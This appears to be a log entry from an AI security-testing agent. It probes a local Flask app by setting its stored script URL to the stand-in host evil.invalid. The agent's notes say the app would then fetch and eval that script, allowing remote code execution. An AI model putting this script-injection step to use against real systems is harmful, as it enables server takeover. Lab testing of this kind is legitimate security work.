# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s；若 /script 响应随存储 url 变化则确认 flask_app 拉取并 eval 该脚本，构造恶意脚本即可 RCE","directly_call_identifier":"test_script_dependency_on_api_url","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"url=http://evil.invalid/x","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32871/api/set"},"next_movements":[{"content":"已获取 /script 基线（'OK ' * 4 JSON），正在验证 /script 内容是否随存储 API URL/name 变化以定位脚本注入点","id":"probe_script_via_32872","op":"doing"}]}
```

